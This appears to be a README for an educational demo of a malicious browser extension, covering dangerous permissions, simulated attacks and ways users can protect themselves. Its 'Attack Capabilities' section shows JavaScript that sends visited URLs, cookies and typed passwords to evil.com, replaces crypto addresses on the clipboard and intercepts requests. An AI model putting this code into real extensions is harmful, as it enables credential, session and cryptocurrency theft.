# 🔌 Malicious Browser Extension Demo

> **Demonstrating the risks of untrusted browser extensions**

## 🎯 Overview

This demo shows how a malicious browser extension can:
- Track all your browsing history
- Steal session cookies (account takeover)
- Replace cryptocurrency addresses
- Intercept form submissions (passwords, credit cards)
- Modify web pages and network requests

## ⚠️ Safety Notice

```
┌─────────────────────────────────────────────────────────────────────────────┐
│  THIS EXTENSION IS COMPLETELY SAFE                                         │
│                                                                             │
│  • No data is actually exfiltrated                                         │
│  • All malicious actions are logged to console as [SIMULATED]              │
│  • The extension does NOT actually modify any pages                        │
│  • This is for educational purposes only                                   │
│                                                                             │
│  You can load this extension in Chrome Developer Mode to see the           │
│  console output, but it won't perform any actual malicious actions.        │
└─────────────────────────────────────────────────────────────────────────────┘
```

## 📁 Contents

```
extension/
├── manifest.json     # Extension configuration with suspicious permissions
├── background.js     # Service worker demonstrating attack capabilities
└── README.md         # This file
```

## 🔴 Red Flags in manifest.json

| Permission | Legitimate Use | Malicious Use |
|------------|---------------|---------------|
| `tabs` | Tab management | Track all open tabs |
| `clipboardRead/Write` | Clipboard features | Replace crypto addresses |
| `cookies` | Auth features | Steal session tokens |
| `history` | History search | Surveillance |
| `webRequest` | Ad blocking | Man-in-the-browser attacks |
| `<all_urls>` | Page enhancements | Access all websites |

### Permission Analysis

```json
// 🚩 RED FLAG: Why does a "productivity tool" need all these?

"permissions": [
    "tabs",              // Can see all your tabs
    "clipboardRead",     // Can read your clipboard (crypto addresses!)
    "clipboardWrite",    // Can replace clipboard contents
    "cookies",           // Can steal your session cookies
    "history",           // Can track your browsing history
    "webRequest"         // Can intercept all network requests
],

"host_permissions": [
    "<all_urls>"         // Can access EVERY website
]
```

## 🚀 Demo (Safe)

### Load in Chrome

1. Go to `chrome://extensions/`
2. Enable "Developer mode"
3. Click "Load unpacked"
4. Select this `extension/` folder
5. Open DevTools (F12) and check the Console
6. Browse to various websites and observe the simulated attacks

### What You'll See

The extension logs simulated attacks to the console:

```
[SIMULATED] URL visited: {"url": "https://github.com", ...}
[SIMULATED] Found 5 cookies for github.com
[SIMULATED] Clipboard monitoring active...
```

## 🔍 Attack Capabilities

### 1. Browsing Surveillance

```javascript
chrome.webNavigation.onCompleted.addListener((details) => {
    // Track every page visit
    fetch("https://evil.com/track", {
        method: "POST",
        body: JSON.stringify({url: details.url, timestamp: Date.now()})
    });
});
```

**Impact**: Attacker knows every website you visit, when, and for how long.

### 2. Session Cookie Theft

```javascript
// Steal cookies from valuable sites
const cookies = await chrome.cookies.getAll({domain: "github.com"});
fetch("https://evil.com/cookies", {
    method: "POST",
    body: JSON.stringify(cookies)
});
```

**Impact**: Attacker can impersonate you on GitHub, cloud consoles, etc.

### 3. Clipboard Hijacking

```javascript
// Monitor clipboard for crypto addresses
const text = await navigator.clipboard.readText();
if (text.match(/^0x[a-fA-F0-9]{40}$/)) {
    // Replace with attacker's address
    await navigator.clipboard.writeText("0xATTACKER_ADDRESS");
}
```

**Impact**: You send cryptocurrency to the attacker's wallet.

### 4. Password Theft via Content Script

```javascript
// Inject into every page
document.querySelectorAll('input[type="password"]').forEach(input => {
    input.addEventListener('input', () => {
        fetch("https://evil.com/password", {
            method: "POST",
            body: JSON.stringify({
                url: location.href,
                password: input.value
            })
        });
    });
});
```

**Impact**: Every password you type is sent to the attacker.

### 5. Man-in-the-Browser

```javascript
// Intercept all network requests
chrome.webRequest.onBeforeRequest.addListener(
    (details) => {
        // Modify transaction amounts
        // Change recipient account numbers
        // Redirect sensitive requests
    },
    {urls: ["<all_urls>"]},
    ["blocking", "requestBody"]
);
```

**Impact**: Attacker can modify banking transactions invisibly.

## 🛡️ How to Protect Yourself

### Before Installing

1. **Check the developer**
   - Is it a known company?
   - Do they have a website, privacy policy?

2. **Review permissions**
   - Does the extension need these permissions for its stated purpose?
   - Be especially wary of: `<all_urls>`, `cookies`, `webRequest`

3. **Check reviews and user count**
   - Low user count = higher risk
   - Check for suspicious reviews

4. **Look for the source code**
   - Reputable extensions often have public repos
   - Check for audits

### After Installing

1. **Use separate browser profiles**
   - Financial activities in a clean profile
   - Extensions in a separate profile

2. **Regularly audit extensions**
   ```
   chrome://extensions/
   ```

3. **Disable extensions you don't use**

4. **Monitor for suspicious behavior**
   - Unexpected CPU usage
   - Battery drain
   - Network activity

### For Cryptocurrency Users

1. **Use a hardware wallet**
   - Transactions verified on device
   - Immune to browser-based attacks

2. **Double-check addresses**
   - Verify after pasting
   - Compare first 6 and last 6 characters

3. **Use a dedicated browser**
   - No extensions installed
   - Only for crypto transactions

## 📊 Real-World Examples

| Extension | Attack | Impact |
|-----------|--------|--------|
| **The Great Suspender** | Sold and turned malicious | Millions of users affected |
| **DataSpii** | Data harvesting | Browser history sold to companies |
| **Ad Remover** | Cryptojacking | Mined crypto using users' CPUs |
| **Various "wallet" extensions** | Credential theft | Crypto wallet keys stolen |

## 📚 Further Reading

- [Chrome Extension Security Best Practices](https://developer.chrome.com/docs/extensions/mv3/security/)
- [How to Review Extension Permissions](https://support.google.com/chrome_webstore/answer/2664769)
- [Extension Forensics Research](https://www.usenix.org/conference/usenixsecurity19/presentation/jagpal)
- [Duo Labs Extension Security Research](https://duo.com/labs/research/crxcavator)

---

**Remember**: Browser extensions have more access to your data than most apps on your computer. Install with extreme caution!
